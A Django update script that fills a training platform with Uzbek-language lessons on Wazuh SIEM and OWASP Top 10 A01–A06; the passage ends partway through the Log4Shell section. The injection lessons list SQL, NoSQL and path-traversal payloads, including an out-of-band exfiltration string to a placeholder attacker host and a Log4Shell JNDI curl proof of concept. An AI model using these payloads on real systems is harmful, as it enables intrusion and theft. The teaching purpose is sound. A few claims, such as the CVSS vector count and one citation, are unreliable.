"""
Rewrite task descriptions with academic-depth content + embedded SVG diagrams.
Idempotent: re-running overwrites the description field.
Run with: .venv/bin/python manage.py shell < scripts/update_task_content.py
"""
from rooms.models import Room, Task


WAZUH = {
    1: """## Wazuh SIEM platformasi — arxitektura va rol

Wazuh — bu **SIEM (Security Information and Event Management)** va **XDR (Extended Detection
and Response)** funksionalligini birlashtirgan ochiq manbali platformadir. U Apache 2.0
litsenziyasi ostida, OpenSearch 2.x forki asosida qurilgan va endpoint telemetriyasini real
vaqtda jamlaydi, normallashtiradi va korrelyatsiya qiladi.

![Wazuh SIEM pipeline](/static/images/rooms/wazuh/siem-pipeline.svg)

### To'rt komponentli pipeline

| № | Komponent | Rol | Port |
|---|-----------|-----|------|
| 1 | **Endpoint agent** | `logcollector`, `syscheck`, `syscollector`, `rootcheck`, `sca` modullari | agent-side |
| 2 | **Manager** (`analysisd`) | log parsing, decoder chain, rule evaluation, alerting | TCP 1514 (agentlar), 55000 (API) |
| 3 | **Indexer** | OpenSearch 2.x — xavfsizlik plagini (shardlar, replikalar, RBAC) | 9200 (REST), 9300 (transport) |
| 4 | **Dashboard** | OpenSearch Dashboards + Wazuh plagini, analitik UI | **443** (HTTPS) |

Ma'lumot oqimi: **agent → manager (secure TCP) → filebeat → indexer → dashboard**.
Filebeat bu yerda transport emas, ma'lumotni Lumberjack protokolida HTTPS orqali indekserga
uzatadigan ship-agent vazifasini bajaradi.

### Auth modeli — ikki alohida domen

- **OpenSearch RBAC** (`admin`, `kibanaserver`, `filebeat_*`) — ma'lumotlarga kirish, indekslar,
  rollar. Ushbu kredentsiallar `internal_users.yml` da bcrypt bilan xeshlangan.
- **Wazuh API** (`wazuh`, `wazuh-wui`) — manager ustida RESTful ishlovchi JWT-asosli avtorizatsiya.
  Tokenlar `ES512` algoritmi bilan imzolanadi, umri 15 daqiqa.

Bu ikki domen **mutlaqo bog'liq emas** — ular bir-birining parollarini hech qachon
ko'rishmaydi. Dashboard plagini esa HAR IKKISIga ulanadi: OpenSearchga saqlanadigan
ma'lumotlar uchun `kibanaserver`, manager APIsiga esa `wazuh-wui` sifatida.

> **Akademik manba:** Wazuh dokumentatsiyasi — *Architecture* bo'limi; NIST SP 800-92
> *Guide to Computer Security Log Management*; Kent & Souppaya (2006).""",

    2: """## Wazuh agentlari — endpoint telemetriya

Wazuh agenti Linux/Windows/macOS/AIX/Solaris hostlarida daemon sifatida ishlaydi. U endpointda
o'ndan ortiq mustaqil moduldan iborat:

![Agent ↔ Manager topology](/static/images/rooms/wazuh/agent-manager.svg)

### Asosiy modullar

| Modul | Vazifa | Konfigurasyon bo'limi |
|-------|--------|----------------------|
| `logcollector` | fayl, syslog, event log, command output yig'adi | `<localfile>` |
| `syscheck` | FIM — fayl o'zgarishlarini kuzatadi | `<syscheck>` |
| `syscollector` | tizim inventari (OS, paketlar, portlar, jarayonlar) | `<wodle name="syscollector">` |
| `rootcheck` | rootkit va anomaliya qidiruvi | `<rootcheck>` |
| `sca` | Security Configuration Assessment — CIS benchmarks | `<sca>` |
| `active-response` | buyruqli javob (masalan IP blokirovkasi) | `<active-response>` |

### Manager bilan aloqa

Agent va manager o'rtasidagi protokol — **OSSEC `secure` protokoli** (UDP/TCP 1514 standart).
Ro'yxatdan o'tish jarayoni ikki bosqichli:

```bash
# 1. Ro'yxatdan o'tish — auth kaliti olish
/var/ossec/bin/agent-auth -m wazuh.manager -p 1515

# 2. Agent ishga tushganda, JWT-emas, ammo o'xshash ishlovchi pre-shared kalit
# bilan authenticated bo'ladi va TCP 1514 orqali events yuboradi
systemctl start wazuh-agent
```

Agent holati manager tomonida uch qiymatga ega:

- **active** — oxirgi heartbeat `agents.disconnection_time` (odatda 10 min) dan kam
- **disconnected** — keep-alive javobi yo'q, lekin databaseda mavjud
- **never_connected** — ro'yxatdan o'tgan, lekin hech qachon ulanmagan

### Clustering va scaling

Katta ishlab chiqarishda bir nechta manager `master` va `worker` rollari bilan klasterga
birlashtiriladi (TCP 1516 intra-cluster). Bu setupda agentlar load balancer orqali taqsimlanadi
va manager-level konfiguratsiya faqat masterda yangilanib, workerlarga replicated bo'ladi.

> **Chuqurroq o'qish:** `ossec.conf` man-page; Wazuh *High Availability* manuali.""",

    3: """## Log tahlili, korrelyatsiya va MITRE ATT&CK

Manager ichida hodisalar **to'rt bosqichli** quvurdan o'tadi:

1. **Pre-decoding** — timestamp, host, dasturning nomi ajratiladi
2. **Decoder chain** — `decoders/*.xml` da regex bilan maydonlar (srcuser, srcip, url, ...) ajratiladi
3. **Rule matching** — `rules/*.xml` — level (0–16), frequency, timeframe mantigi
4. **Alerting** — `alerts.json`, filebeat → indekser, ixtiyoriy active response

![MITRE ATT&CK mapping](/static/images/rooms/wazuh/mitre.svg)

### Rule tizimi — muhim atributlar

```xml
<rule id="5712" level="10" frequency="8" timeframe="120">
  <if_matched_sid>5710</if_matched_sid>          <!-- oldingi sid bilan zanjir -->
  <description>PAM: Multiple failed logins in a small period of time.</description>
  <mitre>
    <id>T1110</id>                                <!-- Brute Force tekhnikasi -->
  </mitre>
  <group>authentication_failures,pci_dss_10.2.4,gdpr_IV_35.7.d,</group>
</rule>
```

**Darajalar (levels)** — 0 (bekor qilingan) dan 16 (eng yuqori) gacha. Amaliyotda:

| Level | Ma'no | Misol |
|-------|-------|-------|
| 0–3 | informational | successful login |
| 4–6 | low | single failed login |
| 7–11 | medium | brute force pattern |
| 12–15 | high | exploitation attempt, RCE |
| 16 | attack | CVE exploit payload aniqlandi |

### Brute-force detektorining anatomiyasi

Klassik SSH brute-force kuzatishi ikki rule bilan amalga oshiriladi:

- **rule 5760** — har bir SSH muvaffaqiyatsiz loginni alohida hodisa sifatida belgilaydi (level 5)
- **rule 5712** — `5710` (yoki `5760` ga o'xshash) 8 marotaba 120 sekundda ishga tushsa, bitta
  yuqori darajali alert (level 10) chiqaradi

Bu `<frequency>` + `<timeframe>` + `<if_matched_sid>` kombinatsiyasi — SIEM qoidalar tilida
`windowed aggregation` paterni deb ataladi.

### MITRE ATT&CK integratsiyasi

Wazuh qoida ichida `<mitre><id>Txxxx</id></mitre>` teglari orqali texnikalarni belgilaydi.
Dashboard esa bu maydonlarni ochilgan matritsada vizualizatsiya qiladi (MITRE ATT&CK Navigator
formatida JSON eksport). Analitik uchun bu **kill chain vizualizatsiyasi** — tahdidning qaysi
bosqichida ekanligini bir qarashda ko'rish imkonini beradi.

> **Referens:** MITRE ATT&CK Enterprise Matrix (v14+); SIEM correlation taksonomiyasi —
> Bhatt et al., *Towards the Development of Realistic Botnet Dataset* (2014).""",

    4: """## File Integrity Monitoring (FIM) — syscheck moduli

FIM tizimdagi kritik fayllarning **hash-asoslangan baselinini** saqlab, har qanday o'zgarishni
(qo'shish, o'zgartirish, o'chirish) alert sifatida chiqaradi. Bu PCI-DSS 11.5, HIPAA 164.312(c)(1),
ISO 27001 A.12.4 talablarining markaziy nazorati.

![FIM scan flow](/static/images/rooms/wazuh/fim-flow.svg)

### Nima saqlanadi — attribut bitmask

Har bir fayl uchun baseline quyidagilarni o'z ichiga oladi:

```xml
<syscheck>
  <directories check_all="yes" realtime="yes" report_changes="yes">/etc,/usr/bin,/usr/sbin</directories>
  <directories check_all="yes" whodata="yes">/root/.ssh,/home</directories>
  <!-- check_all = sha256 + size + owner + group + perm + mtime + inode -->
</syscheck>
```

`check_all="yes"` quyidagini kuzatadi:

- **sha256** (asosiy) + ixtiyoriy MD5/SHA-1 — fayl mazmuni
- **size** — bayt uzunligi
- **owner** (uid/gid), **permissions** (chmod bits)
- **mtime** — modifikatsiya vaqti
- **inode** — inode raqami (fayl tarkibli o'zgarishini aniqlash uchun)

### Uch skanerlash rejimi

1. **Scheduled** (default, 43200 s = 12 soat) — davriy to'liq skan
2. **Realtime** — Linuxda `inotify`, Windowsda ReadDirectoryChangesW chaqiruvi orqali O(1)
3. **Whodata** — Linuxda `auditd`, Windowsda Security Event Log orqali **kim** va **qaysi jarayon**
   o'zgarish kiritgani haqida keng kontekst

### Rule IDlari — FIM hodisalari

| ID | Hodisa | Level |
|----|--------|-------|
| 550 | File modified | 7 |
| 553 | File deleted | 7 |
| 554 | File added | 5 |
| 594 | Registry Key modified (Windows) | 7 |

### Analitik qiymati — ransomware detection

FIM + `frequency`/`timeframe` qoidalari yordamida ransomware hujumini bir necha sekundda
aniqlash mumkin: "60 sekundda 200+ fayl o'zgargan" — bu klassik kripto-locker paterni.
Wazuh'da bunday custom rule `if_matched_group="syscheck"` orqali quriladi.

> **Akademik manba:** RFC 3227 *Guidelines for Evidence Collection*; Garfinkel *Forensic Feature
> Extraction* (2006); ENISA *Indicators of Compromise* taksonomiyasi.""",

    5: """## Zaifliklarni aniqlash — Vulnerability Detection moduli

Wazuh paket inventarini (`syscollector`) rasmiy CVE feedlar bilan korrelyatsiya qiladi va har
bir agent uchun CVSS-ballangan zaifliklar ro'yxatini chiqaradi.

![Vulnerability detection](/static/images/rooms/wazuh/vulnerability.svg)

### Ma'lumot manbalari

| Vendor | Format | Yangilanish |
|--------|--------|-------------|
| NVD (NIST) | JSON feed | kunlik |
| Canonical (Ubuntu) | OVAL / USN | soatlik |
| Red Hat / Alma / Rocky | OVAL | kunlik |
| Debian Security Tracker | JSON | kunlik |
| MSRC (Windows) | CVRF | choyshanba |

Lokal `cve.db` SQLite bazasida saqlanadi. Matching algoritmi — **CPE (Common Platform
Enumeration) URI** taqqoslashi: `cpe:2.3:a:apache:log4j:2.14.1:*:*:*:*:*:*:*` ↔ NVD feed.

### CVSS v3.1 — qisqacha

CVE xavfini hisoblash **Common Vulnerability Scoring System v3.1** bilan amalga oshiriladi.
U ikkita vektorni birlashtiradi: Base, Temporal, Environmental.

```
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H   (Log4Shell = 10.0 Critical)
         │    │    │    │    │   │   │    │
         │    │    │    │    │   │   │    └── Availability impact
         │    │    │    │    │   │   └── Integrity impact
         │    │    │    │    │   └── Confidentiality impact
         │    │    │    │    └── Scope (U=unchanged, C=changed)
         │    │    │    └── User Interaction needed?
         │    │    └── Privileges required
         │    └── Attack Complexity
         └── Attack Vector (N=Network, A=Adjacent, L=Local, P=Physical)
```

Severity shkalasi: **0.1–3.9 Low**, 4.0–6.9 Medium, 7.0–8.9 High, **9.0–10.0 Critical**.

### Qaysi CVE lar aniqlanadi?

- **O'zida ekspluatatsiya qilinishi mumkin** (CVE-2021-44228 Log4Shell, CVE-2022-0778 OpenSSL)
- **Paket versiyasi zaif oralig'ida**, lekin lokal pakaj yamalanmagan
- **End-of-life** paketlar (Ubuntu 18.04 bugungi kunda EOL)

### API orqali eksport

```bash
TOKEN=$(curl -sku wazuh-wui:PASS -XPOST \\
  https://manager:55000/security/user/authenticate | jq -r .data.token)

curl -sk -H "Authorization: Bearer $TOKEN" \\
  "https://manager:55000/vulnerability/001/summary?severity=Critical" \\
  | jq '.data.affected_items[] | {cve, title, severity}'
```

> **Referens manbalar:** FIRST.org *CVSS v3.1 Specification*; Mell et al., NIST IR 7435
> *Common Vulnerability Scoring System*; OWASP *Dependency-Check* (alternative tool).""",

    6: """## Wazuh REST API va RBAC

Manager 55000-portda **RESTful JWT** API ni taqdim etadi. Har bir CRUD operatsiyasi
`resource:action` kortej asosida RBAC bilan himoyalangan.

![API + RBAC](/static/images/rooms/wazuh/api-rbac.svg)

### Auth oqimi

```bash
# 1. Basic auth → JWT
TOKEN=$(curl -sku "wazuh-wui:MyS3cr37P450r.*-" \\
  -X POST https://wazuh.manager:55000/security/user/authenticate \\
  | jq -r .data.token)

# 2. Keyingi barcha so'rovlar Bearer token bilan
curl -sk -H "Authorization: Bearer $TOKEN" \\
  https://wazuh.manager:55000/agents?limit=5 | jq '.data.affected_items[] | .id, .name'
```

Token 15 daqiqa amal qiladi, `ES512` (ECDSA P-521 + SHA-512) bilan imzolanadi. Kalit
`/var/ossec/api/configuration/security/jwt_secret` da saqlanadi — uning o'g'irlanishi butun
API kompromatsiyasini anglatadi.

### RBAC modeli — asosiy kategoriyalar

Har bir policy quyidagicha ifodalanadi:

```json
{
  "actions": ["agent:read", "agent:modify_group"],
  "resources": ["agent:id:001", "agent:group:linux-prod"],
  "effect": "allow"
}
```

| Resource | Action namunalari |
|----------|-------------------|
| `agent` | `read`, `delete`, `modify_group`, `restart` |
| `group` | `read`, `create`, `delete` |
| `rule` | `read` |
| `vulnerability` | `read` |
| `syscheck` | `read`, `clear` |

### Muhim endpointlar

| Method | Endpoint | Rol |
|--------|----------|-----|
| GET | `/agents` | ro'yxat + pagination |
| GET | `/agents/{id}/config/logcollector/localfile` | agent runtime konfiguratsiya |
| PUT | `/agents/{id}/restart` | agentni qayta ishga tushirish |
| GET | `/rules?pretty&search=brute` | qoidalarni izlash |
| GET | `/vulnerability/{agent_id}/summary` | CVE summary |
| GET | `/manager/stats/analysisd` | analysisd metrikalari (EPS, queue size) |
| GET | `/syscollector/{agent_id}/packages` | paket inventari |

### Qoida fayllari — lokal editing

Custom qoidalar `/var/ossec/etc/rules/local_rules.xml`, decoderlar esa
`/var/ossec/etc/decoders/local_decoder.xml` da joylashadi. Har qanday o'zgarishdan keyin:

```bash
/var/ossec/bin/wazuh-control reload   # zero-downtime reload
```

Audit qaydnomasi: `/var/ossec/logs/api.log` — har bir API chaqiruvi user, IP, metod, status kodi
bilan log qilinadi. Bu PCI-DSS 10.2 talabini qondirish uchun majburiy.

> **Referens:** RFC 7519 *JSON Web Token*; RFC 8725 *JWT Best Current Practices*;
> Wazuh API OpenAPI spec — `/api/v4/openapi.json`.""",
}

OWASP = {
    1: """## A01:2021 — Broken Access Control

OWASP Top 10 2021 reytingida **eng yuqori risk**. 318 000+ ilova skanlari natijalari shuni
ko'rsatdiki, 94%ida kamida bitta buzilgan kirish nazorati holati mavjud edi
(*OWASP Top 10 2021 data*).

![IDOR attack flow](/static/images/rooms/owasp/a01-idor.svg)

### IDOR (Insecure Direct Object Reference)

Klassik misol — foydalanuvchi **o'ziga tegishli bo'lmagan** resurslarga to'g'ridan-to'g'ri
havola orqali kirishi:

```http
GET /api/invoices/42   Cookie: sid=alice   → 200 OK (Alice's own invoice)
GET /api/invoices/43   Cookie: sid=alice   → 200 OK  ← BUG! Should be 403
```

Root cause: backend faqat **autentifikatsiya**ni tekshiradi (sid yaroqli), lekin
**avtorizatsiya**ni (bu resurs shu userga tegishlimi?) tekshirmaydi.

### Taksonomiya

| Pattern | Misol |
|---------|-------|
| **Horizontal** | Bir foydalanuvchi boshqa bir foydalanuvchining ma'lumotini ko'radi (`/user/123/profile`) |
| **Vertical** | Oddiy foydalanuvchi admin funksiyasiga kiradi (`/admin/users`) |
| **Context-dependent** | Biznes mantiq buzilishi (bir marta ishlatiladigan kuponni qayta qo'llash) |

### Path traversal — kirish nazoratining kengaytirilgan shakli

```http
GET /download?file=../../../../etc/passwd   → leaks /etc/passwd
```

Himoya qatlamlari:

1. **Kanonikalizatsiya** — `realpath()`, `Path.resolve()` orqali yo'lni yechish
2. **Allowlist** — faqat `/var/app/downloads/` ichidagi fayllarni qabul qilish
3. **Chroot / namespaces** — jarayonni FS namespaceda ishlatish

### Secure-by-design — Capability-based access

IDORni **to'liq yo'q qilish** uchun raqamli IDlar o'rniga **kriptografik tokenlar** ishlatiladi:

```python
# Har bir fayl uchun tasodifiy URL-safe token
invoice.access_token = secrets.token_urlsafe(32)  # 43 belgili, 256-bit
# URL: /api/invoices/s9L5Km...  (bruteforce qilinmaydi)
```

Token + sessiya orqali avtorizatsiya qilish **belgilash tokenini fosh qilmay** ishlaydi.

### Test — Burp Suite Repeater

IDORni aniqlash klassik usul:

1. Alice sifatida loginga kir, `/api/invoices/42` ni Repeaterga yubor
2. Cookie shu holda qoldir, ID ni 43, 44, ... ga o'zgartir
3. **Taqqoslash:** Bob ning invoyslari ham 200 ga javob qaytarayaptimi?

> **Akademik referens:** OWASP *Authorization Cheat Sheet*; NIST SP 800-162 *Guide to
> Attribute-Based Access Control (ABAC)*; Ferraiolo & Kuhn *Role-Based Access Controls* (1992).""",

    2: """## A02:2021 — Cryptographic Failures

Ilgari "Sensitive Data Exposure" deb atalgan. Eng keng tarqalgan xato — **zaif yoki eskirgan
kriptografik algoritmlar**ni ishlatish.

![Password hashing: bad vs good](/static/images/rooms/owasp/a02-crypto.svg)

### Parol xeshlash — 2025 standartlari

Parol xesh **qaytarilmaydigan**, lekin **sekin** va **xotira bo'yicha qimmat** bo'lishi kerak.
MD5/SHA-1/SHA-256 oddiy — GPU/ASIC ustida **10⁹ hashes/sec** tezlikda brute qilinadi.

| Algoritm | Holati | Parametrlar (2025) |
|----------|--------|-------------------|
| MD5 / SHA-1 | ❌ butunlay buzilgan — kollision demo 2017 | — |
| SHA-256 (yakka) | ❌ parollar uchun nomaqbul | — |
| PBKDF2 | ⚠ qabul qilinadi, lekin GPUga qarshi kuchsiz | ≥ 600 000 iter (FIPS 140-3) |
| bcrypt | ✓ qabul qilinadi | cost ≥ 12 |
| scrypt | ✓ yaxshi | N=2¹⁷, r=8, p=1 |
| **Argon2id** | ✓ **tavsiya etilgan** (PHC 2015 g'olib) | m=64 MiB, t=3, p=1 |

```python
# Python — argon2-cffi
from argon2 import PasswordHasher
ph = PasswordHasher(memory_cost=65536, time_cost=3, parallelism=1)
hash = ph.hash("Password1!")     # tuzlash avtomatik, 16-byte random salt
ph.verify(hash, "Password1!")    # True / exception
```

### TLS — bugungi kun minimali

- **TLS 1.2 minimum**, TLS 1.3 tavsiya etilgan (RFC 8446)
- RC4, 3DES, CBC-mode = **o'chirish**
- Perfect Forward Secrecy (ECDHE-\\*)
- HSTS header: `Strict-Transport-Security: max-age=63072000; includeSubDomains; preload`
- OCSP stapling, CAA DNS record

### Simmetrik shifrlash — AEAD majburiy

Ma'lumot shifrlashda **autentifikatsiyalangan shifrlash** (Authenticated Encryption with
Associated Data) ishlating:

- **AES-256-GCM** (FIPS 140-3 tasdiqlangan)
- **ChaCha20-Poly1305** (mobil / ARMda tez)
- **XSalsa20-Poly1305** (libsodium `crypto_secretbox`)

ECB rejimi, CBC-bo'yicha padding oracle — bu 2010-dan beri buzilgan.

### Sensitive data in transit vs at rest

| Zona | Tahdid | Himoya |
|------|--------|--------|
| In transit | eavesdropping | TLS 1.2+, mTLS intra-service |
| At rest (DB) | backup o'g'irlash | column-level encryption, TDE |
| At rest (disk) | fizik kirish | LUKS, BitLocker, FileVault |
| In memory | LiveRAM dump | minimal lifetime, `mlock()`, explicit zeroing |

> **Akademik referens:** NIST SP 800-132 *Password-Based Key Derivation*; RFC 9106
> *Argon2 specification*; NIST SP 800-52r2 *TLS Implementation Guide*; PCI-DSS 4.0 §3.5–3.7.""",

    3: """## A03:2021 — Injection

Injection — attacker-control qilinadigan ma'lumotni interpreter (SQL, NoSQL, OS shell, LDAP,
XPath, template) kontekstiga **strukturali qism** sifatida joylash.

![SQL Injection anatomy](/static/images/rooms/owasp/a03-sqli.svg)

### SQL Injection taksonomiyasi

| Turi | Mexanizm | Namuna payload |
|------|----------|----------------|
| **In-band (classic)** | Javob to'g'ridan-to'g'ri attacker'ga qaytadi | `' UNION SELECT user,pass FROM accounts-- -` |
| **Error-based** | DBMS xato xabari ma'lumotni sizdiradi | `' AND CONVERT(int, @@version)-- -` |
| **Blind boolean** | Kontentdagi farq | `' AND SUBSTRING(pw,1,1)='a' AND '1'='1` |
| **Blind time** | Kechikishni o'lchash | `'; SELECT SLEEP(5)-- -` |
| **Out-of-band** | DNS/HTTP exfiltration | `'; SELECT LOAD_FILE(CONCAT('\\\\\\\\',x,'.attacker.tld\\\\a'))-- -` |

### Nima uchun `string concat` buziladi?

```python
# ❌ BUG — concat: tokenizer bosqichida data SQL bo'lib tushuniladi
q = "SELECT * FROM users WHERE name='" + user_input + "'"
# user_input = "' OR 1=1 --"
# → SELECT * FROM users WHERE name='' OR 1=1 --'
```

Parameterised (yoki prepared) statementlarda esa SQL parser **struktura**ni compile qiladi,
keyin qiymatlar alohida bind qilinadi:

```python
# ✓ Safe — parser payloadni literal sifatida oladi
cur.execute("SELECT * FROM users WHERE name = %s", (user_input,))
```

Bu `?`/`%s`/`$1` sintaksisi **DB protocolida** alohida xabar sifatida yuboriladi (MySQL binary
protocol, PostgreSQL extended query), struktura va qiymat harom omuxta bo'lmaydi.

### Himoya qatlamlari (defense-in-depth)

1. **Parameterised queries / ORM** — birinchi va eng muhim
2. **Stored procedures** (faqat ular parameterised bo'lsa)
3. **Input validation** — allowlist (masalan, `^[a-z0-9_-]{3,32}$` username uchun)
4. **Least-privilege DB user** — app user SELECT/INSERT/UPDATE/DELETE, DDL yoq
5. **WAF** (ModSecurity CRS) — oxirgi qatlam, asosiy himoya emas
6. **Error masking** — prod'da verbose DB xatolari ko'rsatilmasin

### NoSQL injection — MongoDB misoli

```javascript
// Node.js + express + mongoose
// request body: {"user": {"$ne": null}, "pass": {"$ne": null}}
User.findOne({ user: req.body.user, pass: req.body.pass })
// → Qaytaradi birinchi userni, parol tekshirilmaydi!
```

Fix: `express-mongo-sanitize`, schema validation (Joi/Zod), shuningdek **input typing** —
`user` string, object emas.

### XSS (Cross-site Scripting) — client-side injection

XSS — HTML/JS interpreter kontekstiga injectionning brauzer tomonidagi varianti.

![XSS types](data:image/svg+xml;utf8,placeholder)

Tipe-lar:

- **Reflected** — `/search?q=<script>` → server javobida xuddi o'sha holatda qaytaradi
- **Stored** — payload DBga yozilib, keyin har bir foydalanuvchiga yetkaziladi (kommentariya, profil)
- **DOM-based** — server XSSni ko'rmaydi, client JS `innerHTML = location.hash` qiladi

Himoya: **kontekstga mos kodlash** (HTML entity, JS string escape, URL encode, CSS escape),
**CSP** (`Content-Security-Policy: script-src 'self' 'nonce-...'`).

> **Referens:** OWASP *Injection Prevention Cheat Sheet*; Clarke-Salt *SQL Injection Attacks
> and Defense* (2nd ed., 2012); RFC 9110 §8.3 *Content-Type*.""",

    4: """## A04:2021 — Insecure Design

Kod xatosi emas — **arxitektura darajasidagi nuqson**. Kod mukammal yozilgan bo'lishi mumkin,
lekin biznes oqimi kamchiliklari hujumni imkon beradi. Masalan: parol o'zgartirish
"eski parol so'ralmasdan" bajarilsa, attacker cookie o'g'irlagandan keyin accountni to'liq
egallaydi.

![STRIDE threat model](/static/images/rooms/owasp/a04-stride.svg)

### Threat Modelling — STRIDE

Microsoft tomonidan 1999-da ishlab chiqilgan. Har bir data-flow diagrammasi elementi quyidagi
6 kategoriyadan tahdidga duchor bo'lishi mumkin:

| Harf | Tahdid | Qarshi nazorat |
|------|--------|---------------|
| **S** | Spoofing | autentifikatsiya (parol, kalit, sertifikat) |
| **T** | Tampering | butunlik (HMAC, imzo, WORM log) |
| **R** | Repudiation | audit log, digital signature |
| **I** | Information disclosure | shifrlash, kirish nazorati |
| **D** | Denial of Service | rate-limit, quotas, kapasitet rejalashtirish |
| **E** | Elevation of Privilege | least privilege, sandboxing |

### Amaliy jarayon (Microsoft SDL)

1. **Scope** — sistema, aktiv, aktyor (Data Flow Diagram chizish)
2. **Decompose** — trust boundarylar (TB) ni belgilash
3. **Threat identification** — STRIDE har bir TB bo'yicha
4. **Risk scoring** — DREAD (Damage, Reproducibility, Exploitability, Affected users, Discoverability)
5. **Mitigation** — har bir tahdid uchun nazorat
6. **Validation** — pentest, abuse case testing

### Secure Design tamoyillari (Saltzer & Schroeder, 1975)

1. **Least privilege** — minimal kerakli ruxsat
2. **Fail-safe defaults** — default = deny
3. **Complete mediation** — har bir kirishni tekshirish (caching emas)
4. **Open design** — xavfsizlik yashirinlikka emas, kalitlarga asoslanishi kerak (Kerckhoffs prinsipi)
5. **Separation of privilege** — ikki faktor, kvorum
6. **Least common mechanism** — shared resourcelarni minimallash
7. **Psychological acceptability** — UX xavfsiz yo'lni oson qilishi kerak

### Abuse case testing

Har bir **use case** uchun qarama-qarshi **abuse case** yozish:

| Use case | Abuse case |
|----------|-----------|
| Foydalanuvchi kuponni bir marta ishlatadi | Foydalanuvchi bir kuponni 1000 marta tez-tez yuboradi (race) |
| Foydalanuvchi o'z profilini yangilaydi | Foydalanuvchi JSON `role: "admin"` qo'shadi (mass assignment) |
| Foydalanuvchi hisobini boshqa hisobga o'tkazadi | Salbiy summa ko'chirilsa, manba hisob ortadi |

### Real misol — Uber IDOR + race (2022)

Uber uchun dasturchilik jamoasi promo kod rejimida Idempotency'ni to'g'ri bajarmay,
attacker bir kodni 10⁴ marta parallel yuborib, 10⁴ marta promo qaytarganini olish imkonini qilgan.
Bu **biznes mantiq** kamchiligi — kod sintaksisda benuqson, lekin dizayn race-condition'ga yo'l qo'ygan.

> **Referens:** Shostack *Threat Modeling: Designing for Security* (2014); Saltzer & Schroeder
> *The Protection of Information in Computer Systems* (Proc. IEEE, 1975); NIST SP 800-154.""",

    5: """## A05:2021 — Security Misconfiguration

Standart (out-of-the-box) konfiguratsiya hech qachon xavfsiz emas. Eng keng tarqalgan xatolar:
ochiq admin panellari, debug rejimi prodda, eskirgan default parollar, **xavfsizlik
headerlari yo'qligi**.

![Secure HTTP headers](/static/images/rooms/owasp/a05-headers.svg)

### Majburiy HTTP xavfsizlik headerlari

| Header | Maqsad |
|--------|--------|
| `Strict-Transport-Security` | brauzerni HTTPS bilan majburlash (HSTS preload list) |
| `Content-Security-Policy` | XSS ning asosiy mitigatsiyasi — script manbalari |
| `X-Frame-Options: DENY` (yoki CSP `frame-ancestors 'none'`) | clickjacking |
| `X-Content-Type-Options: nosniff` | MIME type sniffing bloklash |
| `Referrer-Policy: strict-origin-when-cross-origin` | Referer leak'ini cheklash |
| `Permissions-Policy` | kamera/mikrofon/geolokatsiya kontrolli |

### Nginx cheat-sheet

```nginx
add_header Strict-Transport-Security "max-age=63072000; includeSubDomains; preload" always;
add_header Content-Security-Policy "default-src 'self'; script-src 'self' 'nonce-$nonce'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'" always;
add_header X-Content-Type-Options nosniff always;
add_header Referrer-Policy strict-origin-when-cross-origin always;
add_header Permissions-Policy "geolocation=(), camera=(), microphone=()" always;
```

### Boshqa klassik xatolar

1. **DEBUG=True production'da** — Django va boshqa frameworklar stack trace'ni foydalanuvchiga ko'rsatadi
2. **Default admin kredensiyali** — `admin/admin`, `tomcat/s3cret`, skanerlash tools ular uchun tekshiradi
3. **Directory listing** — `Options +Indexes` yoqilgan bo'lsa, `/backup/` papkasidagi fayllar ko'rinadi
4. **CORS wildcard** — `Access-Control-Allow-Origin: *` bilan `Access-Control-Allow-Credentials: true`
   kombinatsiyasi = fatal
5. **Verbose error pages** — `.env` yoki `settings.py` yo'lini sizdiradi
6. **Ochiq admin panellari** — `/phpmyadmin`, `/actuator`, `/_cat/indices` (Elasticsearch)
7. **Cloud bucket public ACL** — AWS S3, Azure Blob, GCS defaultlarini tekshir

### CIS Benchmarks va automation

**CIS (Center for Internet Security) Benchmarks** — 100+ mahsulotlar uchun step-by-step xavfsizlik
konfiguratsiyalari. Wazuh'ning **SCA** (Security Configuration Assessment) moduli CIS policylarini
agent ustida avtomatik skan qiladi va buzilishlarni alert qiladi.

```bash
# Wazuh agentida SCA natijalari
cat /var/ossec/logs/sca.log
# yoki API orqali:
curl -sk -H "Authorization: Bearer $T" \\
  https://manager:55000/sca/001 | jq '.data.affected_items[] | {name, pass, fail, score}'
```

### Hardening frameworkari

| Framework | Scope |
|-----------|-------|
| CIS Benchmarks | OS/Application (Linux, Windows, Kubernetes, Docker) |
| DISA STIG | US DoD sertifikatlangan konfiguratsiya |
| Mozilla Observatory | Web site konfiguratsiya (A+/A/B... baho) |
| securityheaders.com | HTTP header audit |

### Docker misol — zaif konfiguratsiya

```dockerfile
# ❌ BAD
FROM ubuntu:latest   # version tanlanmagan, reproduzibli emas
USER root            # container ichida root
RUN apt update && apt install -y curl   # package cache qoldi
```

```dockerfile
# ✓ GOOD
FROM ubuntu:22.04@sha256:abc...   # digest bilan pin
RUN useradd -r app && apt-get update && apt-get install -y --no-install-recommends curl \\
    && rm -rf /var/lib/apt/lists/*
USER app
HEALTHCHECK --interval=30s CMD curl -f http://localhost/health || exit 1
```

> **Referens:** CIS Benchmarks (cisecurity.org); Mozilla Observatory; OWASP Secure Headers Project;
> NIST SP 800-70 *National Checklist Program*.""",

    6: """## A06:2021 — Vulnerable and Outdated Components

Zamonaviy ilovalarning 70–90% kod hajmi — **tashqi bog'liqliklar**. Har bir bog'liqlik —
o'z CVElari bilan. Log4Shell — bunga eng yorqin misol.

![Log4Shell attack chain](/static/images/rooms/owasp/a06-log4shell.svg)

### Case study — Log4Shell (CVE-2021-44228)

2021-yil dekabrda oshkor bo'lgan **CVSS 10.0 Critical** zaiflik. Apache Log4j 2.x kutubxonasida
`${jndi:ldap://...}` string interpolatsiyasi hujumchiga masofadan Java class yuklash va JVM
jarayonida ixtiyoriy kod bajarish imkonini bergan.

**Nima uchun katta ta'sir?**

1. Log4j — Java ekotizimida de-facto standart loggingi — Apache Struts, Elasticsearch, Minecraft, iCloud
2. Payload **har qanday loglangan stringda** ishlaydi — `User-Agent`, `X-Forwarded-For`, hattoki SMS text
3. **Ko'p qavatli** — sub-sub-dependencies orqali ilova **o'ziga tegmay** zaif edi

```bash
# Proof of concept — User-Agent headerida
curl -H "User-Agent: \\${jndi:ldap://attacker.com:1389/a}" http://vulnerable.app/
```

### Mitigatsiya qatlamlari (shu tartibda)

1. **Upgrade** → Log4j 2.17.0+ (JDK 8), 2.12.4 (JDK 7), 2.3.2 (JDK 6)
2. **Runtime flag:** `-Dlog4j2.formatMsgNoLookups=true` (2.10+)
3. **JAR patching** — `zip -q -d log4j-core-*.jar org/apache/logging/log4j/core/lookup/JndiLookup.class`
